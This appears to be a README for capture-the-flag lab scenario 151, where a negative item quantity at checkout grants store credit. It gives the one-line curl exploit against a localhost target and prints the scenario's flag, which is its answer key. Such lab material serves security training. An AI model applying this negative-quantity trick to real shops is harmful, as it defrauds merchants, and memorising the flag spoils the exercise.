# Scenario 151 — Negative quantity in checkout grants store credit

**Port:** 8151 · **Difficulty:** easy · **Mode:** black-box · **Vuln:** BL-NEG

`curl -d 'qty=-2000' http://localhost:8151/cart/add` then `/flag-status`.

## Flag
`FLAG{603657cb7bc868433a25e5d9f40fa136}`
